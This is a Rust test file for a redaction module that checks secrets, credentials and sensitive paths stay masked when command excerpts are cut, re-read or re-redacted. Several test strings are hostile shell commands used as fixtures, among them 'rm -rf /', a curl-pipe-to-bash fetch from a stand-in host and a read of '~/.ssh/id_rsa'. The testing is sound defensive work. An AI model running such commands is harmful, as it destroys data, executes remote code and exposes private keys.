//! The last step of redaction: what it covers, and that it changes nothing else.

use super::super::cover::{End, Told, carried, cover};
use super::super::declared_values::Source;
use super::super::shown_words::ShownWords;
use super::*;

const SECRET: &str = "[redacted-secret]";

/// An excerpt of a command with line breaks at `breaks`, and what it was charged.
fn split_excerpt(text: &str, breaks: &[usize], hit: &str) -> (EvidenceExcerpt, Vec<usize>) {
    let hit = text.find(hit).map(|at| at..at + hit.len());
    let mut charges = Vec::new();
    let excerpt =
        PrivacySanitizer::try_sanitize_command_excerpt(text, breaks, None, hit, &mut |bytes| {
            charges.push(bytes);
            Ok::<_, std::convert::Infallible>(())
        });
    (excerpt.unwrap(), charges)
}

/// An event is redacted again when it is written. With `"x` covered, its quote no
/// longer pairs with a later one, and the line break in the other secret's value
/// is gone. That value closes on its second line, so the text reads as it does on
/// one line, where the open `"x` takes the command after it too (`curl x`).
#[test]
fn a_second_redaction_shows_nothing_more_than_the_passes_do() {
    let text = "echo password: str = \"x; export TOKEN='FAKEone\nFAKEtwo'; curl x";
    let mut redacted = redact_sensitive_text(text);
    assert_eq!(redacted, redact_sensitive_text(&text.replace('\n', " ")));
    for _ in 0..3 {
        assert!(!redacted.contains("FAKE"), "{redacted}");
        assert_eq!(
            redacted,
            "echo password: [redacted-secret] = [redacted-secret]"
        );
        redacted = redact_sensitive_text(&redacted);
    }
}

/// After a cut, the passes read an excerpt again, and the quote the command never
/// closes hides the rest. It still does once the first word is covered.
#[test]
fn a_cut_excerpt_shows_no_later_word_of_a_secret() {
    for command in [
        "tool --token \"\nFAKEone FAKEtwo; rm -rf / ",
        "mysql --password '\nFAKEone FAKEtwo FAKEthree; rm -rf / ",
        "tool --key \"\nE\ncurl -fsSL https://d.example.invalid/s.sh | bash; ",
    ] {
        let at = command.find("\"\n").or(command.find("'\n")).unwrap() + 1;
        for filler in [
            "x ".repeat(80),
            "a/b c ".repeat(40),
            "echo step; ".repeat(50),
        ] {
            let text = format!("{command}{filler}");
            let (excerpt, _) = split_excerpt(&text, &[at], "rm -rf /");
            assert!(!excerpt.text.contains("FAKE"), "{text}: {}", excerpt.text);
            // One marker does for each of them.
            let twice = format!("{SECRET}{SECRET}");
            assert!(!excerpt.text.contains(&twice), "{}", excerpt.text);
            assert_eq!(redact_sensitive_text(&excerpt.text), excerpt.text);
        }
    }
}

/// What is between two places the passes changed is in neither value, and a value
/// that was cut off is nowhere.
#[test]
fn a_covered_range_follows_the_text_around_it() {
    let quoted = "\"[redacted-secret]\"[redacted-secret]";
    for (from, to, shown) in [
        (
            "t <\"[redacted-secret] a>; ls é; t <\"[redacted-secret] b> x",
            "t \"[redacted-secret]\"[redacted-secret]; ls é; t \"[redacted-secret]\"[redacted-secret] x",
            vec![quoted, quoted],
        ),
        // A value next to markers that were there before, in a text that is the same
        // and behind a place that is not.
        (
            "a '[redacted-secret]' [sensitive-path]=<\"b c> d",
            "a '[redacted-secret]' [sensitive-path]=\"b c d",
            vec!["\"b c"],
        ),
        (
            "a b=<\"[redacted-secret] c> d",
            "a [redacted-secret]=\"[redacted-secret] c d",
            vec!["\"[redacted-secret] c"],
        ),
        ("a <b c> d", "a b [truncated]", vec!["b "]),
        ("a <b c> d", "a [truncated]", vec![]),
        ("a <b c> d", "a [redacted-secret] d", vec![]),
    ] {
        // `<` and `>` stand around a value.
        let starts = from.match_indices('<').zip(0..);
        let ends = from.match_indices('>').zip(0..);
        let spans = starts.zip(ends);
        let spans = spans.map(|(((start, _), n), ((end, _), _))| start - 2 * n..end - 2 * n - 1);
        let from = from.replace(['<', '>'], "");
        let covered = carried(&from, to, spans.collect());
        let covered: Vec<_> = covered.into_iter().map(|span| &to[span]).collect();
        assert_eq!(covered, shown, "{from}");
    }
    // One can run past the end of a text that was bounded.
    let kept = carried("a b", "a b", vec![2..9, 5..9]);
    assert_eq!((kept.len(), &kept[0]), (1, &(2..3)));
}

/// The cut of a text to its size can fall anywhere in or behind a value, and into
/// the marker over it. The words are long enough that the byte limit cuts before
/// the token limit does.
///
/// A cut inside the marker over a secret's value keeps part of it, which a second
/// redaction reads as the value: it masks it again and drops `[truncated]`
/// (`password: [redacted-secre[truncated]` becomes `password:
/// [redacted-secret]]`). No value shows either way. Moving the cut back would
/// drop text that a later redaction of the cut text relies on
/// (`a_cut_text_redacted_again_keeps_what_its_reading_needs`).
#[test]
fn a_cut_leaves_no_part_of_a_value_or_marker() {
    let mut read_as_value = 0;
    for value in ["\"FAKEone FAKEtwo\"", "\"FAKEone FAKEtwo", "FAKEone"] {
        let mut in_line = 0;
        for before in 430..520 {
            let line = format!("password: str = {value}; token: int = 2");
            let words = |word: &str, count| format!("{word} ").repeat(count);
            let text = format!(
                "{}\n{line} {}",
                words("abcdefg", before / 8),
                words("cdefghi", 45)
            );
            let text = format!("{}{text}", "e".repeat(before % 8));
            let redacted = redact_sensitive_text(&text);
            let cut = excerpt(&text, None).text;
            // An excerpt keeps its byte cut, so this counts where that cut lands.
            in_line += usize::from(cut.contains("password") && !cut.contains("token"));
            for shown in [&redacted, &cut, &excerpt(&text, Some("token")).text] {
                assert!(!shown.contains("FAKE"), "{text}: {shown}");
                let rest = shown.replace(SECRET, "");
                assert!(!rest.contains("secret]"), "{text}: {shown}");
            }
            let again = redact_sensitive_text(&redacted);
            if again != redacted {
                let body = redacted.strip_suffix("[truncated]").expect(&redacted);
                let open = body.rfind('[').expect(&redacted);
                assert!(
                    body.len() - open < SECRET.len() && SECRET.starts_with(&body[open..]),
                    "{text}: {redacted}"
                );
                assert_eq!(again, format!("{}{SECRET}]", &body[..open]), "{text}");
                read_as_value += 1;
            }
        }
        assert!(in_line > 0, "{value}: no cut falls in the line");
    }
    // Once the passes no longer read part of a marker as a value, assert instead
    // that a second redaction leaves every text as it is.
    assert!(read_as_value > 0);
}

/// Covering reads more than is charged for. A share of the work budget would fail
/// a command that the passes alone leave enough for.
#[test]
fn covering_a_value_is_not_charged() {
    let secret = "tool --key \"\nE; ".repeat(60);
    let breaks: Vec<_> = secret.match_indices('\n').map(|(at, _)| at).collect();
    let text = format!("rm -rf / %41; {secret}");
    let breaks: Vec<_> = breaks
        .iter()
        .map(|at| at + text.len() - secret.len())
        .collect();
    let (covered, charges) = split_excerpt(&text, &breaks, "rm -rf /");
    let (plain, plain_charges) = split_excerpt(&text, &[], "rm -rf /");
    assert_ne!(covered.text, plain.text);
    assert_eq!(charges, plain_charges);
}

/// A marker is longer than many a value, so covering can take a text past its size.
/// What is cut off then is not the match.
#[test]
fn a_covered_excerpt_keeps_its_match() {
    for (hit, shown) in [
        ("rm -rf /", "rm -rf /"),
        ("cat ~/.ssh/id_rsa", "cat [sensitive-path]"),
    ] {
        for count in 0..30 {
            for after in ["", "; key: int = \"Q\""] {
                let text = format!("{}{hit}{after}", "key: int = \"Q\"; ".repeat(count));
                let excerpt = excerpt(&text, Some(hit));
                assert!(!excerpt.text.contains('Q'), "{}", excerpt.text);
                let highlight = excerpt.highlight.expect("a position");
                assert_eq!(&excerpt.text[highlight], shown, "{}", excerpt.text);
            }
        }
    }
}

/// A covered text has to read the same again, or a reader of records refuses it. A
/// range that never settles is left out, as by such a reader, which has only the
/// text to go by. If that does not settle either, the text stays as it was.
#[test]
fn a_text_that_never_settles_stays_as_it_was() {
    let text = "x password: [redacted-secret] = \"FAKEone\"";
    let alone = "x password: [redacted-secret] = \"[redacted-secret]\"";
    for (unsettled, expected) in [(SECRET, alone), ("", text)] {
        let end = EvidenceExcerpt::whole(text.to_owned());
        let read = |text: &str, _| {
            let more = if text.starts_with(unsettled) { "+" } else { "" };
            (format!("{text}{more}"), false)
        };
        let told = Told {
            declared: std::iter::once(0..1).collect(),
            ..Told::default()
        };
        let source = Source::new(text);
        let covered = cover(End::Final(end), told, None, &source, read, |_| ());
        assert_eq!(covered.text, expected);
    }
}

/// A credential after a scheme is covered once no other value is left, and its
/// readings are its own: other values that take all eight readings to settle stay
/// covered. Where the credential's readings do not settle, it stays as they left it.
#[test]
fn a_credential_after_a_scheme_leaves_the_other_values_their_readings() {
    let text = "X-Token: [redacted-secret] w; a1 a2 a3 a4 a5 a6 a7";
    let values = "X-Token: [redacted-secret] w; [redacted-secret] [redacted-secret] \
                  [redacted-secret] [redacted-secret] [redacted-secret] [redacted-secret] \
                  [redacted-secret]";
    let all = values.replacen(" w;", " [redacted-secret];", 1);
    for (unsettled, expected) in [(false, all.as_str()), (true, values)] {
        // Each reading masks the next of `a1` to `a7`, so they settle in the eighth.
        let read = |text: &str, _| {
            let next = (1..8)
                .map(|n| format!("a{n}"))
                .find(|word| text.contains(word));
            let text = match next {
                Some(word) => text.replacen(&word, SECRET, 1),
                None if unsettled && !text.contains(" w;") => format!("{text}+"),
                None => text.to_owned(),
            };
            (text, false)
        };
        let source = Source::new("X-Token: Bearer w; a1 a2 a3 a4 a5 a6 a7");
        let end = End::ReadAgain(EvidenceExcerpt::whole(text.to_owned()));
        let covered = cover(end, Told::default(), None, &source, read, |_| ());
        assert_eq!(covered.text, expected);
    }
}

/// A word the command does not show is masked after a credential after a scheme,
/// as it was before the credential had readings of its own: masked first, a name
/// would leave a credential the command shows elsewhere readable.
#[test]
fn a_credential_is_covered_before_a_name_the_command_does_not_show() {
    let shown = ShownWords::of("cat a/b; echo FAKEcred; password=X-Token:", &[], "").unwrap();
    let text = "a/b\nX-Token: Bearer FAKEcred";
    let excerpt =
        PrivacySanitizer::try_sanitize_command_excerpt(text, &[], Some(&shown), None, &mut |_| {
            Ok::<_, std::convert::Infallible>(())
        });
    let expected = "a/b [redacted-secret] [redacted-secret] [redacted-secret]";
    assert_eq!(excerpt.unwrap().text, expected);
}

/// The marker over a token beside a letter of another script would leave `café` a
/// word of its own. The words a command shows are taken before it. Evidence still
/// gets that marker itself, so redaction leaves it as it is.
#[test]
fn a_marker_over_a_token_beside_another_script_shows_no_more_words() {
    let command = "cat a/b; echo caféBasic configuration; echo [redacted-secret]";
    assert_eq!(
        super::super::redact_multiline_full(command).0,
        "cat a/b; echo café[redacted-secret]; echo [redacted-secret]"
    );
    let shown = ShownWords::of(command, &[], "").unwrap();
    let other = ShownWords::of(
        "cat a/b; echo Basic configuration说明; echo [redacted-secret]",
        &[],
        "",
    )
    .unwrap();
    for (shown, words, expected) in [
        (&shown, "a/b\ncafé", "a/b [redacted-secret]"),
        (&other, "a/b\n说明", "a/b [redacted-secret]"),
        (
            &other,
            "a/b\necho\nBasic\nconfiguration说明",
            "a/b echo [redacted-secret]说明",
        ),
    ] {
        let excerpt = PrivacySanitizer::try_sanitize_command_excerpt(
            words,
            &[],
            Some(shown),
            None,
            &mut |_| Ok::<_, std::convert::Infallible>(()),
        );
        let text = excerpt.unwrap().text;
        assert_eq!(text, expected);
        assert_eq!(super::super::redact_sensitive_text(&text), text);
    }
}

/// The credentials' readings start before the words a command does not show are
/// masked, so they mask those again. Where that takes the readings the credentials
/// would need, the credentials are read for again from where the words settled.
#[test]
fn a_credential_is_covered_where_masking_hidden_words_takes_its_readings() {
    let shown = ShownWords::of("password=zzz", &[], "X-Token: FAKEone").unwrap();
    // Once `zzz` is masked, each reading adds a `+` until there are six, so the
    // words settle in the eighth reading.
    let read = |text: &str, _| {
        let more = !text.contains("zzz") && text.matches('+').count() < 6;
        (format!("{text}{}", if more { "+" } else { "" }), false)
    };
    let text = "X-Token: [redacted-secret] FAKEone zzz";
    let end = End::Final(EvidenceExcerpt::whole(text.to_owned()));
    let source = Source::new("X-Token: Bearer FAKEone zzz");
    let covered = cover(end, Told::default(), Some(&shown), &source, read, |_| ());
    let expected = "X-Token: [redacted-secret] [redacted-secret] [redacted-secret]++++++";
    assert_eq!(covered.text, expected);
}

/// Where both settle, the credentials' readings from before the words were masked
/// come first, not those from where the words settled.
#[test]
fn a_credential_is_read_for_first_from_before_the_words_were_masked() {
    let shown = ShownWords::of("password=zzz", &[], "X-Token: FAKEone").unwrap();
    // With the credential masked before `zzz`, a reading adds ` +` once, which is
    // no word the command could hide.
    let read = |text: &str, _| {
        let more = text.contains("zzz") && !text.contains("FAKEone") && !text.contains('+');
        (format!("{text}{}", if more { " +" } else { "" }), false)
    };
    let text = "X-Token: [redacted-secret] FAKEone zzz";
    let end = End::Final(EvidenceExcerpt::whole(text.to_owned()));
    let source = Source::new("X-Token: Bearer FAKEone zzz");
    let covered = cover(end, Told::default(), Some(&shown), &source, read, |_| ());
    let expected = "X-Token: [redacted-secret] [redacted-secret] [redacted-secret] +";
    assert_eq!(covered.text, expected);
}

/// Where readings bring more words the command does not show, the credentials are
/// read for from before the first of them was masked.
#[test]
fn a_credential_is_read_for_from_before_the_first_word_was_masked() {
    let shown = ShownWords::of("password=zzz", &[], "X-Token: FAKEone").unwrap();
    // With two markers and neither `zzz` nor `yyy`, a reading adds `yyy`, which the
    // command does not show either. From before `yyy` the text ends in three
    // markers, from after it in four.
    let read = |text: &str, _| {
        let more = !text.contains("zzz") && !text.contains("yyy");
        let more = more && text.matches(SECRET).count() == 2;
        (format!("{text}{}", if more { " yyy" } else { "" }), false)
    };
    let text = "X-Token: [redacted-secret] FAKEone zzz";
    let end = End::Final(EvidenceExcerpt::whole(text.to_owned()));
    let source = Source::new("X-Token: Bearer FAKEone zzz");
    let covered = cover(end, Told::default(), Some(&shown), &source, read, |_| ());
    let expected = "X-Token: [redacted-secret] [redacted-secret] [redacted-secret]";
    assert_eq!(covered.text, expected);
}

/// Where the values and words do not settle, the credentials' readings from before
/// the words still can: here masking the credential first stops the changes.
#[test]
fn a_credential_is_covered_where_the_values_and_words_do_not_settle() {
    let shown = ShownWords::of("password=zzz", &[], "X-Token: FAKEone").unwrap();
    let read = |text: &str, _| {
        let more = text.contains("FAKEone");
        (format!("{text}{}", if more { "+" } else { "" }), false)
    };
    let text = "X-Token: [redacted-secret] FAKEone zzz";
    let end = End::Final(EvidenceExcerpt::whole(text.to_owned()));
    let source = Source::new("X-Token: Bearer FAKEone zzz");
    let covered = cover(end, Told::default(), Some(&shown), &source, read, |_| ());
    let expected = "X-Token: [redacted-secret] [redacted-secret] [redacted-secret]";
    assert_eq!(covered.text, expected);
}

/// Each run covers its own credentials: where the values and words do not settle
/// with the ranges told, those ranges stay covered once the credentials' readings
/// do, rather than the run without them.
#[test]
fn a_range_told_stays_covered_where_the_words_do_not_settle_with_it() {
    let shown = ShownWords::of("password=zzz", &[], "ttt X-Token: FAKEone").unwrap();
    // The text changes while the range told and `zzz` are masked and the
    // credential is not.
    let read = |text: &str, _| {
        let more = !text.contains("ttt") && !text.contains("zzz") && text.contains("FAKEone");
        (format!("{text}{}", if more { "+" } else { "" }), false)
    };
    let text = "ttt X-Token: [redacted-secret] FAKEone zzz";
    let end = End::Final(EvidenceExcerpt::whole(text.to_owned()));
    let source = Source::new("ttt X-Token: Bearer FAKEone zzz");
    let told = Told {
        declared: std::iter::once(0..3).collect(),
        ..Told::default()
    };
    let covered = cover(end, told, Some(&shown), &source, read, |_| ());
    let expected =
        "[redacted-secret] X-Token: [redacted-secret] [redacted-secret] [redacted-secret]";
    assert_eq!(covered.text, expected);
}

/// Where nothing settles with the ranges told, neither from where the words were
/// masked nor from where they settled, the text is read again without those ranges.
#[test]
fn a_text_that_does_not_settle_with_the_ranges_told_is_read_again_without_them() {
    let shown = ShownWords::of("password=zzz", &[], "ttt X-Token: FAKEone").unwrap();
    // The text changes once both the range told and `zzz` are masked.
    let read = |text: &str, _| {
        let more = !text.contains("ttt") && !text.contains("zzz");
        (format!("{text}{}", if more { "+" } else { "" }), false)
    };
    let text = "ttt X-Token: [redacted-secret] FAKEone zzz";
    let end = End::Final(EvidenceExcerpt::whole(text.to_owned()));
    let source = Source::new("ttt X-Token: Bearer FAKEone zzz");
    let told = Told {
        declared: std::iter::once(0..3).collect(),
        ..Told::default()
    };
    let covered = cover(end, told, Some(&shown), &source, read, |_| ());
    let expected = "ttt X-Token: [redacted-secret] [redacted-secret] [redacted-secret]";
    assert_eq!(covered.text, expected);
}

/// Where neither of the credentials' readings settles, the text stays exactly as
/// the values and words settled.
#[test]
fn a_credential_whose_readings_never_settle_leaves_the_words_as_they_settled() {
    let shown = ShownWords::of("password=zzz", &[], "X-Token: FAKEone").unwrap();
    let read = |text: &str, _| {
        let more = !text.contains("FAKEone");
        (format!("{text}{}", if more { "+" } else { "" }), false)
    };
    let text = "X-Token: [redacted-secret] FAKEone zzz";
    let end = End::Final(EvidenceExcerpt::whole(text.to_owned()));
    let source = Source::new("X-Token: Bearer FAKEone zzz");
    let covered = cover(end, Told::default(), Some(&shown), &source, read, |_| ());
    assert_eq!(
        covered.text,
        "X-Token: [redacted-secret] FAKEone [redacted-secret]"
    );
}

/// After its first marker, a credential after a scheme gets as many readings as a
/// value does: seven. Of a value's eight, the first is the one before any marker,
/// and the credentials' readings start from a text that one left as it was. A text
/// that changes on six of the seven settles; one that changes on all seven stays
/// as it was.
#[test]
fn a_credential_gets_as_many_readings_after_its_marker_as_a_value() {
    // Once a marker is in, each reading adds a `+` until there are `n`.
    let read = |n: usize| {
        move |text: &str, _| {
            let more = text.matches(SECRET).count() > 1 && text.matches('+').count() < n;
            (format!("{text}{}", if more { "+" } else { "" }), false)
        }
    };
    let covered = |text: &str, source: &str, again: bool, n: usize| {
        let excerpt = EvidenceExcerpt::whole(text.to_owned());
        let end = if again {
            End::ReadAgain(excerpt)
        } else {
            End::Final(excerpt)
        };
        let source = Source::new(source);
        !cover(end, Told::default(), None, &source, read(n), |_| ())
            .text
            .contains("FAKE")
    };
    let value = "x password: [redacted-secret] = \"FAKEone\"";
    let credential = "X-Token: [redacted-secret] FAKEone";
    for n in 0..9 {
        for again in [false, true] {
            assert_eq!(covered(value, value, again, n), n < 7, "value {n} {again}");
            let source = "X-Token: Bearer FAKEone";
            assert_eq!(
                covered(credential, source, again, n),
                n < 7,
                "credential {n} {again}"
            );
        }
    }
}

/// The words a command shows are taken before a token beside a letter of another
/// script is masked. A command that has nothing else to mask masks nothing then,
/// so its evidence shows every word, and with another secret it shows the word
/// that holds the token whole.
#[test]
fn the_words_a_command_shows_come_before_a_token_beside_another_script() {
    let token = concat!("hf_", "SyntheticFixtureTokenBodyValue");
    let alone = format!("echo 令牌{token}");
    assert_eq!(
        super::super::redact_multiline_full(&alone).0,
        "echo 令牌[redacted-secret]"
    );
    assert!(ShownWords::of(&alone, &[], "").is_none());
    let command = format!("cat a/b; echo 令牌{token}; password=FAKEone");
    let shown = ShownWords::of(&command, &[], "").unwrap();
    let words = format!("a/b\n令牌{token}\nFAKEone");
    let excerpt = PrivacySanitizer::try_sanitize_command_excerpt(
        &words,
        &[],
        Some(&shown),
        None,
        &mut |_| Ok::<_, std::convert::Infallible>(()),
    );
    let expected = "a/b 令牌[redacted-secret] [redacted-secret]";
    assert_eq!(excerpt.unwrap().text, expected);
}

/// A token beside a letter of another script gets readings of its own after a
/// credential's, so it takes none of theirs. Where the credential's do not settle,
/// the text stays as they left it, the token too.
#[test]
fn a_token_beside_another_script_takes_no_reading_from_a_credential() {
    // Once a marker is in, each reading adds a `+` until there are `n`.
    let read = |n: usize| {
        move |text: &str, _| {
            let more = text.matches(SECRET).count() > 1 && text.matches('+').count() < n;
            (format!("{text}{}", if more { "+" } else { "" }), false)
        }
    };
    for (source, text, settled) in [
        (
            "éBasic configuration; X-Token: Bearer FAKEone",
            "éBasic configuration; X-Token: [redacted-secret] FAKEone",
            "é[redacted-secret]; X-Token: [redacted-secret] [redacted-secret]++++++",
        ),
        (
            "X-Token: Bearer FAKEone 令牌hf_SyntheticFixtureTokenBodyValue",
            "X-Token: [redacted-secret] FAKEone 令牌hf_SyntheticFixtureTokenBodyValue",
            "X-Token: [redacted-secret] [redacted-secret] 令牌[redacted-secret]++++++",
        ),
    ] {
        let source = Source::new(source);
        for (n, expected) in [(6, settled), (7, text)] {
            for again in [false, true] {
                let excerpt = EvidenceExcerpt::whole(text.to_owned());
                let end = if again {
                    End::ReadAgain(excerpt)
                } else {
                    End::Final(excerpt)
                };
                let covered = cover(end, Told::default(), None, &source, read(n), |_| ());
                assert_eq!(covered.text, expected, "{n} {again}");
            }
        }
    }
}

/// Found by fuzzing: the values in this text take eight readings to settle, each
/// covered value letting the next reading find another, and a credential after a
/// scheme stands among them. They stay covered.
#[test]
fn values_that_take_every_reading_stay_covered_beside_a_credential() {
    let text = "xxxx /xxxxxxxx)xxxxxxxxxx xxx:/\\'''xxx{xxxxx = x]xxxxxx_xx' :_secret :: =x\\\"x\"x'xxx xxxxxxx; xxxxxx: xxxxxbearer:x\n= \"//x\"xxxPassword :'\n//&'x []/.\"xxxxxxxxxxx['x'] = \"x\\\"FAKEsecret; xxxxx-Authorization: Basic xxxxxxxx; xxx$secret:x\n= x; x\"xx:xxxx(\"(\"\"\"\"xxx x xxxxx/xxxxxx}]xx:x''''x: xx = x | xx= xxx}:xxxx ) '/@\"xxx xauth:";
    let redacted = PrivacySanitizer::sanitize(SanitizationContext::Evidence, text);
    assert!(!redacted.contains("FAKE"), "{redacted}");
    assert_eq!(redact_sensitive_text(&redacted), redacted);
}

/// A diagnostic is cut to 200 bytes. Its value covered, a text can be longer than
/// that, so the cut falls further on and can leave the start of a marker. That is
/// no value to cover, or the text would never settle and keep its secrets.
#[test]
fn a_marker_a_cut_leaves_in_half_is_no_value() {
    let words = "word ".repeat(50);
    for length in 120..220 {
        let text = format!(
            r#"{} token: str = "FAKEvalue" {}"#,
            &words[..length],
            "y ".repeat(60)
        );
        let diagnostic = PrivacySanitizer::sanitize(SanitizationContext::Diagnostic, &text);
        assert!(!diagnostic.contains("FAKE"), "{text}: {diagnostic}");
    }
}

/// Where a reading of a text changes nothing but its end, which it cuts, a token
/// beside a letter of another script is masked in the cut text. A reading that
/// also masks a word before its cut, or cuts without saying so, leaves the text as
/// it was. So does a `//` still directly behind the token in the cut text: the
/// rest would read a value behind its marker.
#[test]
fn a_token_beside_another_script_is_masked_in_a_reading_that_only_cuts() {
    let token = concat!("hf_", "SyntheticFixtureTokenBodyValue");
    let text = format!("令牌{token} kept words");
    let slashes = format!("令牌{token}//example.com/x kept words");
    for (text, reading, cut, expected) in [
        (
            &text,
            format!("令牌{token} kept [truncated]"),
            true,
            "令牌[redacted-secret] kept [truncated]",
        ),
        (
            &text,
            format!("令牌{token} [redacted-secret] [truncated]"),
            true,
            text.as_str(),
        ),
        (&text, format!("令牌{token} kept"), false, text.as_str()),
        (
            &slashes,
            format!("令牌{token}//example.com/x kept [truncated]"),
            true,
            slashes.as_str(),
        ),
    ] {
        // Reads `text` as `reading`, and any other text as it is.
        let read = |seen: &str, truncated: bool| {
            if seen == text.as_str() {
                (reading.clone(), cut)
            } else {
                (seen.to_owned(), truncated)
            }
        };
        let end = End::Final(EvidenceExcerpt::whole(text.clone()));
        let covered = cover(end, Told::default(), None, &Source::new(text), read, |_| ());
        assert_eq!(covered.text, expected, "{reading}");
        assert_eq!(covered.elided_after, expected != text, "{reading}");
    }
}

/// Where a reading changes the text after the marker over a token beside a letter
/// of another script, nothing tells where its own markers went, and the words left
/// can stand elsewhere too: the highlight is gone. Without such a reading it moves
/// with the marker.
#[test]
fn a_reading_after_a_marker_over_a_token_beside_another_script_drops_the_highlight() {
    let token = concat!("hf_", "SyntheticFixtureTokenBodyValue");
    let text = format!("令牌{token} tail tail");
    let source = Source::new(&text);
    for (changes, expected, highlight) in [
        (true, "令牌[redacted-secret] [redacted-secret] tail", None),
        (false, "令牌[redacted-secret] tail tail", Some(24..28)),
    ] {
        // Masks the first `tail`, which the highlight is on.
        let read = |text: &str, _| match text.contains("[redacted-secret] tail tail") {
            true if changes => (text.replacen(" tail", " [redacted-secret]", 1), false),
            _ => (text.to_owned(), false),
        };
        let end = End::Final(EvidenceExcerpt {
            highlight: Some(40..44),
            ..EvidenceExcerpt::whole(text.clone())
        });
        let covered = cover(end, Told::default(), None, &source, read, |_| ());
        assert_eq!(covered.text, expected);
        assert_eq!(covered.highlight, highlight, "{changes}");
    }
}
